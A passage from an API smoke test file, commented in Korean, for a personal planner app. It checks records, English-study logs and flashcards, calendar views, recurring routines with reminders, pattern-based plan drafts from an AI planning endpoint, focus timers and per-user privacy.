  // 못함으로 표시한 계획은 하루 기록에도 missed 로 남아야 AI 채점이 '못함'으로 읽어요 (예전엔 빠졌어요)
  await call("a", "PATCH", `/plans/${pp.id}`, { missed: true });
  await call("a", "POST", "/records", { day: "2026-09-28" });
  r = await call("a", "GET", "/records?day=2026-09-28"); ok(r.data.record?.data.plans.find((p) => p.text === "a만 아는 계획")?.missed === true, "record keeps missed flag (AI score reads 못함)");
  await call("a", "PATCH", `/plans/${pp.id}`, { missed: false });
  r = await call("b", "GET", "/records?day=2026-09-28"); ok(r.data.record === null, "b cannot see a's record");
  r = await call("a", "GET", "/records/days?year=2026"); ok(r.data.days.some((d) => d.day === "2026-09-28"), "record days list");
});

// ---- 영어 (ENGLISH-OS) ----
await section("english", async () => {
  const D = "2026-09-29";
  r = await call("a", "PUT", "/english/day", { day: D, blocks: { words: 55, sound: 30, speak: 70, recall: 20 }, checks: [true, false, true], newwords: 32, mistakes: 3, mood: "좋음", sentence: "I just moved here from Korea.", note: "첫날" });
  ok(r.status === 200 && r.data.day?.minutes === 175 && r.data.day?.spoken === 100, "english day: minutes/spoken computed by server");
  r = await call("a", "PUT", "/english/day", { day: "2026-10-03", blocks: { words: 70, sound: 45, speak: 120, pattern: 40, review: 25 } });
  ok(r.data.day?.minutes === 300 && r.data.day?.blocks.pattern === 40 && r.data.day?.blocks.recall === 0, "english weekend day keeps extra blocks");
  r = await call("a", "PUT", "/english/day", { day: D, mood: "최고" }); ok(r.status === 400, "english bad mood rejected");
  r = await call("a", "PUT", "/english/day", { day: D, blocks: { words: 601 } }); ok(r.status === 400, "english block > 600 rejected");
  r = await call("a", "PUT", "/english/day", { day: D, note: "x".repeat(2001) }); ok(r.status === 400, "english long note rejected");
  r = await call("a", "GET", "/english/day?day=" + D); ok(r.data.day?.sentence === "I just moved here from Korea." && r.data.day?.checks[2] === true, "english day read back");
  r = await call("b", "GET", "/english/day?day=" + D); ok(r.status === 200 && r.data.day === null, "english day private to owner");
  r = await call("a", "GET", "/english/days?from=2026-09-28&to=2026-10-05");
  ok(r.data.days?.length === 2 && r.data.days[0].day === D && r.data.days[1].minutes === 300, "english days range");
  r = await call("a", "GET", "/english/days?from=2026-01-01&to=2027-03-01"); ok(r.status === 400, "english days range > 400 rejected");
  r = await call("a", "PUT", "/english/day", { day: "2026-10-03", blocks: {}, checks: [false] }); ok(r.data.day === null, "english empty day deletes row");
  r = await call("a", "GET", "/english/days?from=2026-09-28&to=2026-10-05"); ok(r.data.days.length === 1, "english deleted day gone");

  r = await call("a", "POST", "/english/phrases", { day: D, ko: "그거 제가 할게요", en: "I'll take care of it.", chunk: "take care of it" });
  ok(r.status === 201 && r.data.phrase?.id, "english phrase added"); const ph = r.data.phrase?.id;
  r = await call("a", "POST", "/english/phrases", { en: "no korean" }); ok(r.status === 400, "english phrase needs ko");
  await call("a", "POST", "/english/phrases", { ko: "두 번째" });
  r = await call("a", "GET", "/english/phrases"); ok(r.data.phrases?.length === 2 && r.data.phrases[0].ko === "두 번째", "english phrases newest first");
  r = await call("b", "GET", "/english/phrases"); ok(r.data.phrases?.length === 0, "english phrases private");
  r = await call("b", "DELETE", "/english/phrases/" + ph); ok(r.status === 404, "b cannot delete a's phrase");
  r = await call("a", "DELETE", "/english/phrases/" + ph); ok(r.status === 200, "english phrase deleted");
  r = await call("a", "GET", "/english/phrases"); ok(r.data.phrases.length === 1, "english phrase list after delete");

  const review = (result, today = D, card_id = "s:12") => call("a", "POST", "/english/cards/review", { card_id, result, today });
  r = await review("good"); ok(r.data.card?.box === 1 && r.data.card?.due === "2026-09-30", "leitner good: box 1, due +1");
  r = await review("good"); ok(r.data.card?.box === 2 && r.data.card?.due === "2026-10-01", "leitner good: box 2, due +2");
  for (let i = 0; i < 4; i++) r = await review("good");
  ok(r.data.card?.box === 5 && r.data.card?.due === "2026-10-14" && r.data.card?.reps === 6, "leitner caps at box 5, due +15");
  r = await review("again", "2026-10-14"); ok(r.data.card?.box === 1 && r.data.card?.due === "2026-10-15" && r.data.card?.reps === 7, "leitner again: back to box 1");
  r = await review("meh"); ok(r.status === 400, "leitner bad result rejected");
  r = await review("good", D, "x".repeat(41)); ok(r.status === 400, "leitner card id > 40 rejected");
  r = await call("a", "GET", "/english/cards"); ok(r.data.cards?.length === 1 && r.data.cards[0].card_id === "s:12", "english cards list");
  r = await call("b", "GET", "/english/cards"); ok(r.data.cards?.length === 0, "english cards private");
  r = await fetch(BASE + "/english/data.json"); const ed = await r.json().catch(() => null);
  ok(r.status === 200 && ed?.sentences?.length === 60 && ed?.patterns?.length === 91, "english data.json served");
});

// ---- 캘린더: 날짜별 할 일 · 하루 한 페이지 ----
await section("calendar", async () => {
  const F = "2027-01-15";
  let r = await call("a", "POST", "/plans", { scope: "day", period: "D:" + F, text: "캘린더 할 일", start: "09:30" });
  const pid = r.data.plan?.id;
  await call("a", "POST", "/plans", { scope: "day", period: "D:" + F, text: "두 번째 할 일" });
  await call("a", "PATCH", "/plans/" + pid, { done: true });
  await call("a", "POST", "/logs", { day: F, at: "10:00", text: "집중", kind: "focus", mins: 40 });
  await call("a", "PUT", "/diary", { day: F, mood: 4, body: "캘린더 일기" });
  r = await call("a", "GET", `/calendar?from=2027-01-01&to=2027-01-31`);
  const c = r.data.days?.[F];
  ok(r.status === 200 && c?.total === 2 && c?.done === 1 && c?.todos[0]?.text === "캘린더 할 일" && c?.focus === 40 && c?.mood === 4, "calendar month: todos, done, focus, diary per day");
  r = await call("a", "GET", "/calendar/day?day=" + F);
  ok(r.status === 200 && r.data.plans?.length === 2 && r.data.logs?.length === 1 && r.data.diary?.body === "캘린더 일기", "calendar day page bundles plans, logs, diary");
  r = await call("b", "GET", `/calendar?from=2027-01-01&to=2027-01-31`); ok(r.status === 200 && !r.data.days?.[F], "calendar private to owner");
  r = await call("b", "GET", "/calendar/day?day=" + F); ok(r.data.plans?.length === 0 && !r.data.diary, "calendar day private to owner");
  r = await call("a", "GET", "/calendar?from=2027-01-01&to=2027-03-31"); ok(r.status === 400, "calendar range > 43 days rejected");
  r = await call("a", "GET", "/calendar/day?day=2027-02-30"); ok(r.status === 400, "calendar impossible date rejected");
});

// ---- 할 일별 집중 (logs.plan_id → plans.focus_mins) · 주간 회고 숫자 ----
await section("auto-focus", async () => {
  // 지금(KST) 시작하는 계획에 자동 집중을 켜면 → RoomHub 가 바로 '시작'으로 보고 focus-due 에 나와요
  const k = new Date(Date.now() + 9 * 3600e3), D = k.toISOString().slice(0, 10), hhmm = k.toISOString().slice(11, 16);
  const id = (await call("a", "POST", "/plans", { scope: "day", period: "D:" + D, text: "자동 집중 시험", start: hhmm, mins: 50 })).data.plan.id;
  const loose = (await call("a", "POST", "/plans", { scope: "day", period: "D:" + D, text: "시각 없음" })).data.plan.id;
  r = await call("a", "PATCH", "/plans/" + loose, { auto_focus: 20 }); ok(r.status === 400, "auto_focus needs a start time (400)");
  r = await call("b", "PATCH", "/plans/" + id, { auto_focus: 20 }); ok(r.status === 403, "cannot set someone else's auto_focus (403)");
  r = await call("a", "PATCH", "/plans/" + id, { auto_focus: 20 }); ok(r.status === 200 && r.data.plan.auto_focus === 20, "auto_focus saved (20)");
  r = await call("a", "GET", "/plans/focus-due"); ok(r.data.plans?.some((p) => p.id === id && p.mins === 20 && p.start === hhmm), "plan due now shows in focus-due");
  r = await call("b", "GET", "/plans/focus-due"); ok(!r.data.plans?.some((p) => p.id === id), "focus-due is only mine");
  r = await call("a", "GET", "/plans/focus-open"); ok(r.data.plans?.some((p) => p.id === id && p.mins === 20 && p.until - p.at === 20 * 60e3), "plan in its time slot shows in focus-open (catch-up)");
  r = await call("b", "GET", "/plans/focus-open"); ok(!r.data.plans?.some((p) => p.id === id), "focus-open is only mine");
  await call("a", "PATCH", "/plans/" + id, { missed: true }); r = await call("a", "GET", "/plans/focus-open"); ok(!r.data.plans?.some((p) => p.id === id), "missed plan → not in focus-open");
  await call("a", "PATCH", "/plans/" + id, { missed: false });
  r = await call("a", "PATCH", "/plans/" + id, { auto_focus: null }); ok(r.status === 200 && r.data.plan.auto_focus === null, "auto_focus off (null)");
  r = await call("a", "GET", "/plans/focus-due"); ok(!r.data.plans?.some((p) => p.id === id), "turned off → not due");
  await call("a", "DELETE", "/plans/" + id); await call("a", "DELETE", "/plans/" + loose);
});

// ---------- 계획 패턴 ('AI로 짜기'가 쓰는 지난 기록 요약 · 초안 — src/patterns.js). 먼 앞날(2031-03-07 금)을 '오늘'로 줘서 다른 구역의 계획과 섞이지 않게 ----------
// ---------- 반복 일정 (src/routines.js) — 만들기 · 2주 채우기 · 하루 지우기 · 끄기 · 시각 바꾸기 · 남의 것 · 시간표 계획으로 · 알림 ----------
await section("routines", async () => {
  const k = new Date(Date.now() + 9 * 3600e3), today = k.toISOString().slice(0, 10);
  const add = (d, n) => new Date(Date.parse(d) + n * 864e5).toISOString().slice(0, 10), dow = (d) => new Date(d + "T00:00:00Z").getUTCDay();
  const span = Array.from({ length: 14 }, (_, i) => add(today, i)), want = (days) => span.filter((d) => days.includes(dow(d)));
  const dayPlans = async (text) => ((await call("a", "GET", `/plans?days=${today}..${add(today, 13)}`)).data.plans || []).filter((p) => p.text === text).sort((x, y) => (x.period < y.period ? -1 : 1));
  const days = (ps) => ps.map((p) => p.period.slice(2)).join(",");
  const made = [];
  // 오늘이 아닌 세 요일 — 오늘 요일이 끼면 저녁 7시가 지나 돌릴 때 오늘 회차가 '지난 것'이 돼서 끄기 · 지우기 결과가 시각마다 달랐어요
  const W3 = [1, 2, 4].map((n) => (dow(today) + n) % 7).sort((x, y) => x - y);
  try {
    r = await call("a", "POST", "/plans/routines", { text: "반복 영어 회화", days: W3, start: "19:00", mins: 60, remind: 10 });
    const rid = r.data?.routine?.id; made.push(rid);
    let ps = await dayPlans("반복 영어 회화");
    ok(r.status === 201 && r.data.routine.days.join() === W3.join() && r.data.routine.remind === 10 && days(ps) === want(W3).join() && ps.every((p) => p.start === "19:00" && p.mins === 60 && p.ref === `routine:${rid}:${p.period.slice(2)}`),
      `반복을 만들면 2주치가 하루 계획에 들어가요 (${ps.length}개 · ${days(ps)})`);
    r = await call("a", "POST", "/plans/routines", { text: "x", days: [], start: "19:00" }); ok(r.status === 400, "routines: 요일 없이 만들면 400");
    await call("a", "GET", "/plans/routines"); r = await call("a", "GET", "/plans/routines");
    ps = await dayPlans("반복 영어 회화");
    const st = r.data.routines.find((x) => x.id === rid)?.stats;
    ok(ps.length === want(W3).length && new Set(ps.map((p) => p.period)).size === ps.length && st && st.week && st.rate8 && st.byDow.length === 3 && st.streak === 0 && st.next === want(W3)[0],
      `같은 날 두 번 들어가지 않아요 (${ps.length}개 · 다음 ${st?.next})`);
    // 하루 지우기 → 반복을 고쳐 다시 채워도 그날은 비어 있어요
    const fut = want(W3).filter((d) => d > today), victim = fut[1], vp = ps.find((p) => p.period === "D:" + victim);
    await call("a", "DELETE", "/plans/" + vp.id);
    r = await call("a", "PATCH", "/plans/routines/" + rid, { mins: 45 });
    ps = await dayPlans("반복 영어 회화");
    const skip = d1(`SELECT COUNT(*) AS n FROM routine_skips WHERE routine_id = '${rid}' AND day = '${victim}'`)[0].n;
    ok(r.status === 200 && !ps.some((p) => p.period === "D:" + victim) && ps.filter((p) => p.period > "D:" + today).every((p) => p.mins === 45) && skip === 1,
      `하루를 지우면 그날만 빠지고 다시 생기지 않아요 (${victim} 빠짐 · 남은 ${ps.length}개)`);
    // 끄기: 끝낸 건 남고 앞날 안 한 것만 빠져요 → 다시 켜면 채워져요
    const keep = ps.find((p) => p.period > "D:" + today);
    await call("a", "PATCH", "/plans/" + keep.id, { done: true });
    r = await call("a", "PATCH", "/plans/routines/" + rid, { active: false });
    const offPs = await dayPlans("반복 영어 회화");
    r = await call("a", "PATCH", "/plans/routines/" + rid, { active: true });
    const onPs = await dayPlans("반복 영어 회화");
    ok(offPs.filter((p) => p.period > "D:" + today).map((p) => p.id).join() === keep.id && onPs.length === ps.length && r.data.routine.active === true && r.data.routine.stats.week.total >= 1,
      `끄면 앞날 안 한 것만 빠지고 지난 기록은 남아요 (끔 ${offPs.length}개 → 켬 ${onPs.length}개)`);
    // 시각 바꾸기
    r = await call("a", "PATCH", "/plans/routines/" + rid, { start: "20:30" });
    ps = await dayPlans("반복 영어 회화");
    ok(r.status === 200 && ps.filter((p) => p.period > "D:" + today && !p.done).every((p) => p.start === "20:30") && ps.find((p) => p.id === keep.id)?.start === "19:00",
      "시각을 바꾸면 앞날 것이 새 시각으로 바뀌어요");
    // 남의 반복
    const b1 = await call("b", "PATCH", "/plans/routines/" + rid, { start: "06:00" }), b2 = await call("b", "DELETE", "/plans/routines/" + rid), bl = await call("b", "GET", "/plans/routines");
    ok(b1.status === 403 && b2.status === 403 && !(bl.data.routines || []).some((x) => x.id === rid), "남의 반복은 고칠 수 없어요");
    // 시간표 계획으로 만들기
    const tom = add(today, 1), pl = (await call("a", "POST", "/plans", { scope: "day", period: "D:" + tom, text: "반복 시험 독서", start: "07:30", mins: 40 })).data.plan;
    r = await call("a", "POST", "/plans/routines", { from_plan: pl.id });
    const rid2 = r.data?.routine?.id; made.push(rid2);
    ps = await dayPlans("반복 시험 독서");
    const again = await call("a", "POST", "/plans/routines", { from_plan: pl.id });
    ok(r.status === 201 && r.data.routine.days.join() === String(dow(tom)) && days(ps) === want([dow(tom)]).filter((d) => d >= tom).join() && ps[0].id === pl.id && ps.every((p) => p.start === "07:30" && p.mins === 40) && again.status === 409,
      `시간표 계획으로 반복을 만들어요 (${days(ps)})`);
    // 앞날 계획으로 만들면 그날부터 (그 앞 주는 비워 둬요) · 반복 범위 밖 길이(12시간)는 600분으로
    const far = add(today, 9), fp = (await call("a", "POST", "/plans", { scope: "day", period: "D:" + far, text: "반복 먼 근무", start: "09:00", mins: 720 })).data.plan;
    r = await call("a", "POST", "/plans/routines", { from_plan: fp.id }); made.push(r.data?.routine?.id);
    ps = await dayPlans("반복 먼 근무");
    ok(r.status === 201 && r.data.routine.mins === 600 && days(ps) === far && ps[0].id === fp.id, `앞날 계획으로 만들면 그날부터 채워요 (${days(ps)} · ${r.data?.routine?.mins}분)`);
    // 지운 회차를 되돌리기(⌘Z = 같은 글로 다시 만들기 + ref) → 반복과 다시 이어지고 '지운 날' 표시도 떼요
    const back = (await dayPlans("반복 영어 회화")).find((p) => p.period > "D:" + today && !p.done);
    await call("a", "DELETE", "/plans/" + back.id);
    const sk1 = d1(`SELECT COUNT(*) AS n FROM routine_skips WHERE routine_id = '${rid}' AND day = '${back.period.slice(2)}'`)[0].n;
    const re = (await call("a", "POST", "/plans", { scope: "day", period: back.period, text: back.text, start: back.start, mins: back.mins, ref: back.ref })).data.plan;
    const re2 = (await call("a", "POST", "/plans", { scope: "day", period: back.period, text: back.text, start: back.start, mins: back.mins, ref: back.ref })).data.plan;
    const bad = (await call("b", "POST", "/plans", { scope: "day", period: back.period, text: "반복 남의 ref", start: "10:00", mins: 10, ref: back.ref })).data.plan;
    const sk2 = d1(`SELECT COUNT(*) AS n FROM routine_skips WHERE routine_id = '${rid}' AND day = '${back.period.slice(2)}'`)[0].n;
    await call("a", "DELETE", "/plans/" + re2.id); await call("b", "DELETE", "/plans/" + bad.id);
    ok(sk1 === 1 && re.ref === back.ref && sk2 === 0 && re2.ref === null && bad.ref === null, `지운 회차를 되돌리면 반복과 다시 이어져요 (지운 날 ${sk1} → ${sk2} · 두 번째 ${re2.ref} · 남의 것 ${bad.ref})`);
    // 알림: 오늘 12:00 반복 → 12:00 에 알람 → 받아 가면 한 번만
    r = await call("a", "POST", "/plans/routines", { text: "반복 알림 점심", days: [dow(today)], start: "12:00", mins: 30 }); made.push(r.data?.routine?.id);
    const noon = Date.parse(`${today}T12:00:00Z`) - 9 * 3600e3;
    // 반복 회차가 많아도(D1 묶음 값 100개 한도) 알람이 멈추지 않게 — 반복 없는 가짜 회차 120개를 같이 둬요
    d1(`INSERT INTO plans (id, user_id, scope, period, text, done, missed, start, mins, sort, created_at, updated_at, ref) VALUES ${Array.from({ length: 120 }, (_, i) => `('smk-rt-many-${i}', (SELECT id FROM users WHERE username = 't_a${tag}'), 'day', 'D:${today}', '반복 가짜 ${i}', 0, 0, '12:00', 10, 0, 0, 0, 'routine:fake${i}:${today}')`).join(",")}`);
    const take = (dev) => call("a", "POST", "/plans/routines/take", { endpoint: dev });
    const t1 = await call("a", "POST", `/plans/routines/run?now=${noon}`), take1 = await take("https://push.example/mac"), take2 = await take("https://push.example/mac"), takeP = await take("https://push.example/phone"), t2 = await call("a", "POST", `/plans/routines/run?now=${noon}`);
    const n1 = (take1.data.notices || []).find((x) => x.title === "반복 알림 점심");
    ok(t1.status === 200 && t1.data.sent >= 1 && n1?.body === "지금 시작 · 12:00 · 30분" && n1.url === `/#/calendar/${today}` && !(take2.data.notices || []).length && t2.data.sent === 0 && !(take1.data.notices || []).some((x) => x.title === "반복 시험 독서" || /^반복 가짜/.test(x.title)),
      `알림 시각이 된 반복만 한 번 알려요 (${take1.data.notices?.length}개 → ${take2.data.notices?.length}개 · 가짜 회차 120개와 같이)`);
    ok((takeP.data.notices || []).some((x) => x.title === "반복 알림 점심"), `폰과 맥에 한 번씩 알려요 (맥 ${take1.data.notices?.length} → 맥 다시 ${take2.data.notices?.length} · 폰 ${takeP.data.notices?.length})`);
    r = await call("a", "DELETE", "/plans/routines/" + rid);
    ps = await dayPlans("반복 영어 회화");
    const remake = await call("a", "POST", "/plans/routines", { from_plan: keep.id }); made.push(remake.data?.routine?.id);
    ok(r.status === 200 && ps.map((p) => p.id).join() === keep.id && ps[0].ref === null && remake.status === 201, `반복을 지우면 남은 계획은 보통 계획이 돼요 (남은 ${ps.length}개 · ref ${ps[0]?.ref} · 다시 반복으로 ${remake.status})`);
  } finally {
    for (const id of made) if (id) await call("a", "DELETE", "/plans/routines/" + id);
    d1("DELETE FROM plans WHERE text LIKE '반복 %' AND user_id IN (SELECT id FROM users WHERE username IN ('t_a" + tag + "', 't_b" + tag + "'))");
  }
});

await section("plan-patterns", async () => {
  const D0 = "2031-03-07", day = (n) => new Date(Date.parse(D0) + n * 864e5).toISOString().slice(0, 10), TOM = day(1);
  const uid = (await call("a", "GET", "/me")).data.user.id, t = Date.now(), q = (v) => (v == null ? "NULL" : `'${v}'`);
  const rows = [];
  for (let i = 1; i <= 14; i++) {
    rows.push([`스모크 러닝 ${i}km`, "07:00", 30, 1], [`스모크 수학 문제집 ${i}단원`, "15:00", 90, i % 2], ["스모크 야식 일기", "23:00", 30, 0]);
    if (i <= 3) rows.push(["스모크 밀린 보고서", null, null, 0]);
    for (const x of rows.splice(-(i <= 3 ? 4 : 3))) rows.push([day(-i), ...x]);
  }
  d1(`INSERT INTO plans (id, user_id, scope, period, text, done, start, mins, sort, created_at, updated_at) VALUES ${rows.map((x, i) => `('smk-pat-${tag}-${i}', '${uid}', 'day', 'D:${x[0]}', '${x[1]}', ${x[4]}, ${q(x[2])}, ${x[3] ?? "NULL"}, ${i}, ${t}, ${t})`).join(", ")}`);
  // 이번 달 목표 하나 (관련된 일을 한 번도 안 함) · 수학 문제집 계획마다 타이머 실제 집중 60분 (90분 잡고)
  const { isoWeekKey } = await import("../src/lib/plan-patterns.js");
  d1(`INSERT INTO plans (id, user_id, scope, period, text, done, sort, created_at, updated_at) VALUES ('smk-pat-${tag}-g1', '${uid}', 'month', 'M:${D0.slice(0, 7)}', '포트폴리오 사이트 다듬기', 0, 0, ${t}, ${t}), ('smk-pat-${tag}-g2', '${uid}', 'week', '${isoWeekKey(D0)}', '스모크 러닝 매일', 0, 1, ${t}, ${t})`);
  d1(`INSERT INTO logs (id, user_id, day, at, text, kind, mins, plan_id, created_at) VALUES ${rows.map((x, i) => [x, i]).filter(([x]) => x[1].startsWith("스모크 수학")).map(([x, i]) => `('smk-pat-${tag}-f${i}', '${uid}', '${x[0]}', '16:40', '집중', 'focus', 60, 'smk-pat-${tag}-${i}', ${t})`).join(", ")}`);
  try {
    r = await call("a", "GET", `/plans/patterns?day=${D0}&time=08:00&q=${encodeURIComponent("스모크 수학 공부 계획 짜줘")}`);
    const L = (r.data.lines || []).join("\n"), d0 = r.data.drafts?.[0], by = Object.fromEntries((d0?.items || []).map((x) => [x.text, x]));
    ok(r.status === 200 && r.data.days === 14 && /금요일마다[^\n]*스모크 러닝 07:00 30분/.test(L) && /시간대별 완료율: 아침 100% · 낮 50% · 밤 0%/.test(L) && /밀리고 있는 일:[^\n]*스모크 밀린 보고서/.test(L),
      `patterns: 14일 기록 → 요일 습관 · 시간대별 완료율 · 밀린 일 (${r.status} · ${r.data.days}일)`);
    ok(d0?.day === D0 && by["스모크 수학 문제집"]?.start === "15:00" && by["스모크 수학 문제집"].mins === 60 && /금요일마다 · 2번 중 2번/.test(by["스모크 수학 문제집"].why) && !by["스모크 러닝"],
      `patterns: 오늘 초안 — 하던 일은 하던 시각에, 지난 시각(07:00 러닝)은 빼요 (${(d0?.items || []).map((x) => `${x.start} ${x.text}`).join(" | ")})`);
    ok(by["스모크 야식 일기"]?.start < "12:00" && by["스모크 야식 일기"].why === "밤엔 0%만 끝내서 아침에" && by["스모크 밀린 보고서"]?.start < "12:00" && /최근 7일 중 3일 밀림/.test(by["스모크 밀린 보고서"].why),
      `patterns: 못 끝내는 밤 일 · 밀린 일은 아침으로 (${by["스모크 야식 일기"]?.start} · ${by["스모크 밀린 보고서"]?.start})`);
    ok(r.data.drafts?.[1]?.day === TOM && r.data.drafts[1].items.some((x) => x.text === "스모크 러닝" && x.start === "07:00") && r.data.usual > 0, "patterns: 내일 초안은 하루 전체 · 평소 끝내는 양");
    const goalIt = d0?.items.find((x) => x.kind === "goal"), math = by["스모크 수학 문제집"];
    ok(r.data.goals?.length === 1 && r.data.goals[0].text === "포트폴리오 사이트 다듬기" && goalIt?.text === "포트폴리오 사이트 다듬기" && /이번 달 목표 「포트폴리오 사이트 다듬기」 · 최근 7일 0번/.test(goalIt.why),
      `patterns: 아직 손 안 댄 목표만 초안에 (이번 주에 한 '러닝 매일'은 빼요) — ${JSON.stringify(r.data.goals)}`);
    ok(math?.mins === 60 && math.was === 90 && /실제론 1시간/.test(math.why), `patterns: 타이머 실제 집중(60분)으로 길이 보정 (${math?.mins} · 원래 ${math?.was})`);
    ok(r.data.week?.title === "이번 주" && r.data.week.days[0].day === D0 && r.data.week.days.at(-1).day === day(2) && /이번 주 남은 3일/.test(r.data.week.say) && r.data.week.days.filter((d) => d.items.some((x) => x.text === "스모크 밀린 보고서")).length === 1,
      `patterns: 이번 주 초안 — 남은 날(금~일) 날마다 · 밀린 일은 첫날만 (${r.data.week?.days.map((d) => d.day).join(",")})`);
    ok(r.data.vecs?.have >= 4 && r.data.similar?.includes("스모크 수학 문제집"), `patterns: 이름 벡터를 만들고 요청과 비슷한 지난 일을 찾아요 (벡터 ${r.data.vecs?.have}/${r.data.vecs?.of} · ${r.data.similar})`);
    const vec = d1(`SELECT COUNT(*) AS n, MIN(LENGTH(vec)) AS len FROM plan_vecs WHERE user_id = '${uid}' AND key LIKE '스모크%'`)[0];
    ok(vec.n >= 4 && vec.len === 1368, `patterns: plan_vecs 에 1바이트 벡터로 저장 (${vec.n}줄 · ${vec.len}자)`);
    r = await call("a", "GET", `/plans/patterns?day=${D0}&time=08:00`);
    ok(r.data.vecs?.made === 0 && !r.data.similar?.length, "patterns: 두 번째는 새로 만들지 않고, 주제 없는 요청은 비슷한 일을 찾지 않아요");
    r = await call("b", "GET", `/plans/patterns?day=${D0}`); ok(r.status === 200 && r.data.days === 0 && !r.data.drafts.length, "patterns: 내 기록만 (남의 패턴은 안 보여요)");
    r = await call("a", "GET", "/plans/patterns?day=nope"); ok(r.status === 200, "patterns: 날짜가 이상하면 오늘로");
    // 그날 이미 있는 계획은 초안에서 빠져요
    const dup = (await call("a", "POST", "/plans", { scope: "day", period: "D:" + D0, text: "스모크 수학 문제집 99단원", start: "15:00", mins: 90 })).data.plan.id;
    r = await call("a", "GET", `/plans/patterns?day=${D0}&time=08:00`); ok(!r.data.drafts[0].items.some((x) => x.text === "스모크 수학 문제집"), "patterns: 이미 있는 계획은 초안에서 빼요");
    await call("a", "DELETE", "/plans/" + dup);
    // 계획 AI: 조건 없는 첫 요청은 AI 를 부르지 않고 초안 그대로 (모의 · 진짜 AI 모두 같은 답)
    const ask = (content, more = {}) => call("a", "POST", "/ai/plan", { messages: [{ role: "user", content }], scope: "day", periods: { day: "D:" + D0 }, day: D0, time: "08:00", ...more });
    r = await ask("평소 내 패턴대로 오늘 시간표 짜 줘");
    ok(r.status === 200 && r.data.model === "내 패턴" && !r.data.steps.length && r.data.plan?.scope === "day" && r.data.plan.day === null && r.data.plan.items.length >= 3 && r.data.plan.items.every((x) => x.why) && /^지난 14일 기록으로 평소 금요일 흐름대로 오늘 시간표를 짰어요\./.test(r.data.text) && r.data.basis?.days === 14 && r.data.basis.lines.length >= 4,
      `ai/plan: 조건 없는 요청 → 초안 그대로 · 항목마다 근거 (${r.status} · ${r.data.model} · ${r.data.plan?.items.length}개)`);
    r = await ask("내일 계획 짜줘"); ok(r.data.model === "내 패턴" && r.data.plan?.day === TOM && /내일 시간표를/.test(r.data.text), `ai/plan: '내일 계획' 은 내일 날짜로 (${r.data.plan?.day})`);
    r = await ask("평소대로 오늘 계획 짜 줘", { scope: "week" }); ok(r.data.model !== "내 패턴", "ai/plan: 주 계획에는 하루 초안을 쓰지 않아요");
    r = await ask("이번 주 계획 짜 줘", { scope: "week" });
    ok(r.status === 200 && r.data.model === "내 패턴" && r.data.plan?.title === "이번 주" && r.data.plan.days?.length === 3 && r.data.plan.days.every((d) => d.items.length && d.items.every((x) => x.why)), `ai/plan: '이번 주 계획 짜 줘' → 요일별 초안 그대로 (${r.data.plan?.days?.map((d) => d.day + ":" + d.items.length).join(" ")})`);
    r = await ask("다음 주 계획 짜 줘", { scope: "week" });
    ok(r.data.model === "내 패턴" && r.data.plan?.title === "다음 주" && r.data.plan.days?.[0]?.day === day(3) && r.data.plan.days.length === 7, `ai/plan: '다음 주 계획 짜 줘' → 다음 주 월~일 (${r.data.plan?.days?.[0]?.day} …)`);
    if (aiMock) { r = await ask("오늘은 수학 위주로 계획 짜줘"); ok(r.status === 200 && r.data.model !== "내 패턴" && r.data.basis?.days === 14, "ai/plan: 조건 있는 요청은 AI 로 (패턴은 근거로 같이 가요)"); }
  } finally {
    d1(`DELETE FROM plans WHERE id LIKE 'smk-pat-${tag}-%'`); d1(`DELETE FROM logs WHERE id LIKE 'smk-pat-${tag}-%'`); d1(`DELETE FROM plan_vecs WHERE user_id = '${uid}' AND (key LIKE '스모크%' OR key = '포트폴리오 사이트 다듬기')`);
  }
});

await section("focus", async () => {
  const W = "2027-W10", D1 = "2027-03-08", D2 = "2027-03-09";
  const aid = (await call("a", "GET", "/me")).data.user.id, bid = (await call("b", "GET", "/me")).data.user.id;
  const p1 = (await call("a", "POST", "/plans", { scope: "day", period: "D:" + D1, text: "회고용 할 일", start: "09:00", mins: 60 })).data.plan.id;
  await call("a", "POST", "/plans", { scope: "day", period: "D:" + D2, text: "못 끝낸 일" });
  await call("a", "PATCH", "/plans/" + p1, { done: true });
  r = await call("a", "POST", "/logs", { day: D1, at: "09:00", text: "집중", kind: "focus", mins: 30, plan_id: p1 });
  ok(r.status === 201 && r.data.log?.plan_id === p1, "log carries plan_id");
  await call("a", "POST", "/logs", { day: D2, at: "10:00", text: "집중", kind: "focus", mins: 15, plan_id: p1 });
  await call("a", "POST", "/logs", { day: "2027-03-10", at: "11:00", text: "메모만", kind: "note" });
  r = await call("a", "POST", "/logs", { day: D1, at: "12:00", text: "x", kind: "focus", mins: 5, plan_id: "no-such-plan" }); ok(r.status === 400, "log with unknown plan_id rejected (400)");
  r = await call("a", "POST", "/logs", { day: D1, at: "12:00", text: "x", kind: "focus", mins: 5, plan_id: 123 }); ok(r.status === 400, "log with non-string plan_id rejected (400)");
  r = await call("b", "POST", "/logs", { day: D1, at: "12:00", text: "x", kind: "focus", mins: 5, plan_id: p1 }); ok(r.status === 403, "log on someone else's plan rejected (403)");
  r = await call("a", "GET", `/plans?periods=D:${D1},D:${D2}`);
  ok(r.data.plans.find((p) => p.id === p1)?.focus_mins === 45 && r.data.plans.every((p) => typeof p.focus_mins === "number"), "plans carry focus_mins (30+15=45)");
  r = await call("b", "GET", `/plans?periods=D:${D1}&user=${aid}`);
  ok(r.data.plans.find((p) => p.id === p1)?.focus_mins === 45 && r.data.plans.find((p) => p.id === p1)?.text === "회고용 할 일", "friends (open plans) see focus_mins with the plan");
  const p3 = (await call("a", "POST", "/plans", { scope: "day", period: "D:" + D2, text: "지울 할 일" })).data.plan.id;
  const l3 = (await call("a", "POST", "/logs", { day: D2, at: "13:00", text: "집중", kind: "focus", mins: 0, plan_id: p3 })).data.log.id;
  await call("a", "DELETE", "/plans/" + p3);
  r = await call("a", "GET", "/logs?day=" + D2); ok(r.data.logs.some((l) => l.id === l3 && l.plan_id === null), "deleting a plan keeps its logs (plan_id → null)");
  r = await call("a", "GET", "/calendar/day?day=" + D1); ok(r.data.study_mins === 30 && r.data.logs.some((l) => l.plan_id === p1), "calendar day: study_mins + log plan_id");

  await call("a", "PUT", "/english/day", { day: "2027-03-11", blocks: { words: 40 } });
  await call("a", "PUT", "/diary", { day: "2027-03-12", mood: 3, body: "회고에 안 나와야 하는 비밀 일기" });
  const rec = (await call("a", "POST", "/records", { day: D1 })).data.record;
  r = await call("a", "GET", "/review/week?week=" + W);
  const ma = r.data.members?.find((m) => m.user_id === aid), mb = r.data.members?.find((m) => m.user_id === bid);
  ok(r.status === 200 && r.data.week === W && r.data.from === "2027-03-08" && r.data.to === "2027-03-14", "review week range (Mon~Sun)");
